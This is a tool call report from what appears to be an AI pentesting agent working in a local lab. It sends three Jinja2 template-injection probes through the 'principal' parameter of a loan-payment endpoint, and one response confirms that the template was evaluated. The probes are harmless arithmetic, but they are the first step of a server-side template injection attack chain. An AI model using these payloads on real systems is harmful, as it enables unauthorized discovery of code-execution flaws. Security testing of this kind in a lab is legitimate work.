# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MrF5NIB3AkyIsCdpuz4PL1me8W
- **Identifier**: ssti_chain_probe

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form: {}
fuzztag: true
headers:
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg
https: auto
max-body-size: 4096
max-requests: 3
method: GET
query:
    payment: "100"
    principal: '{{params::row(v1)}}'
    term: "60"
redirect-times: 3
runtime_id: ac98b3e4-18a3-4352-8360-a861a714933a
timeout: 10
url: http://127.0.0.1:32859/total_loan_payments
variables:
    v1:
        - '{%print(lipsum|string|list)%}'
        - '{%print(lipsum|string)%}'
        - '{%print(1234|string|int+5678|string|int)%}'
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 48,
      "duration_ms": 9,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25print%28lipsum%7Cstring%7Clist%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25print%28lipsum%7Cstring%7Clist%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 336,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:49:58 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 48\r\n\r\nComputed `loan_principal` value is not a number.",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3165927942.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:49:58 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 48\r\n\r\nComputed `loan_principal` value is not a number.",
      "response_received": true,
      "response_size": 302,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25print%28lipsum%7Cstring%7Clist%29%25%7D\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 48,
      "duration_ms": 12,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25print%28lipsum%7Cstring%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25print%28lipsum%7Cstring%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 329,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:49:58 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 48\r\n\r\nComputed `loan_principal` value is not a number.",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2798992497.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nDate: Fri, 04 Dec 2026 04:49:58 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 48\r\n\r\nComputed `loan_principal` value is not a number.",
      "response_received": true,
      "response_size": 302,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25print%28lipsum%7Cstring%29%25%7D\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 133,
      "duration_ms": 14,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25print%281234%7Cstring%7Cint%2B5678%7Cstring%7Cint%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25print%281234%7Cstring%7Cint%2B5678%7Cstring%7Cint%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 355,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:49:58 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 133\r\n\r\n\n        { \"loan_principal\": \"6912\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2243930462.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:49:58 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 133\r\n\r\n\n        { \"loan_principal\": \"6912\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_received": true,
      "response_size": 376,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25print%281234%7Cstring%7Cint%2B5678%7Cstring%7Cint%29%25%7D\u0026term=60"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-1185253783.txt",
  "request_completed_count": 3,
  "request_count": 3,
  "request_sent_count": 3,
  "response_received_count": 3,
  "status_code_distribution": {
    "200": 1,
    "400": 2
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 3 requests, concurrent=1 ===
[info] [1/3] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Clist%29%25%7D&term=60 -> status=400, body=48 bytes, duration=9ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/3] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%29%25%7D&term=60 -> status=400, body=48 bytes, duration=12ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/3] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%281234%7Cstring%7Cint%2B5678%7Cstring%7Cint%29%25%7D&term=60 -> status=200, body=133 bytes, duration=14ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-1185253783.txt
[info] === Batch Request Summary ===
Total: 3, Sent: 3, Responses: 3, Filtered: 0, Transport errors: 0
Status distribution: map[200:1 400:2]

--- Request #1 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Clist%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Clist%29%25%7D&term=60
HTTPS: false
Status: 400
Size: 48 bytes
Duration: 9ms
request #1 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Clist%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3165927942.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 04:49:58 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 48

Computed `loan_principal` value is not a number.

--- Request #2 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%29%25%7D&term=60
HTTPS: false
Status: 400
Size: 48 bytes
Duration: 12ms
request #2 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2798992497.txt
Response:
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 04:49:58 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 48

Computed `loan_principal` value is not a number.

--- Request #3 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25print%281234%7Cstring%7Cint%2B5678%7Cstring%7Cint%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25print%281234%7Cstring%7Cint%2B5678%7Cstring%7Cint%29%25%7D&term=60
HTTPS: false
Status: 200
Size: 133 bytes
Duration: 14ms
request #3 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25print%281234%7Cstring%7Cint%2B5678%7Cstring%7Cint%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2243930462.txt
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:49:58 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 133


        { "loan_principal": "6912" ,"monthly_payment": "100.0", "loan_term_amount": "60", "total_loan_payments": "6000.0" }
        

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%7Clist%29%25%7D&term=60 | 400 | 48 | 9ms | 
2 | /total_loan_payments?payment=100&principal=%7B%25print%28lipsum%7Cstring%29%25%7D&term=60 | 400 | 48 | 12ms | 
3 | /total_loan_payments?payment=100&principal=%7B%25print%281234%7Cstring%7Cint%2B5678%7Cstring%7Cint%29%25%7D&term=60 | 200 | 133 | 14ms | 

[info] multi-packet summary: requests=3, sent=3, responses=3, filtered=0, errors=0, status=map[200:1 400:2]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/20_do_http_request_ssti_chain_probe/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/20_do_http_request_ssti_chain_probe/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/20_do_http_request_ssti_chain_probe/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/20_do_http_request_ssti_chain_probe/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/20_do_http_request_ssti_chain_probe/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/20_do_http_request_ssti_chain_probe/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1481_session_20261204_ac98b/task_react-http12700132859do_you_know_tha-3MrEZGWx/tool_calls/20_do_http_request_ssti_chain_probe/manifest.json)
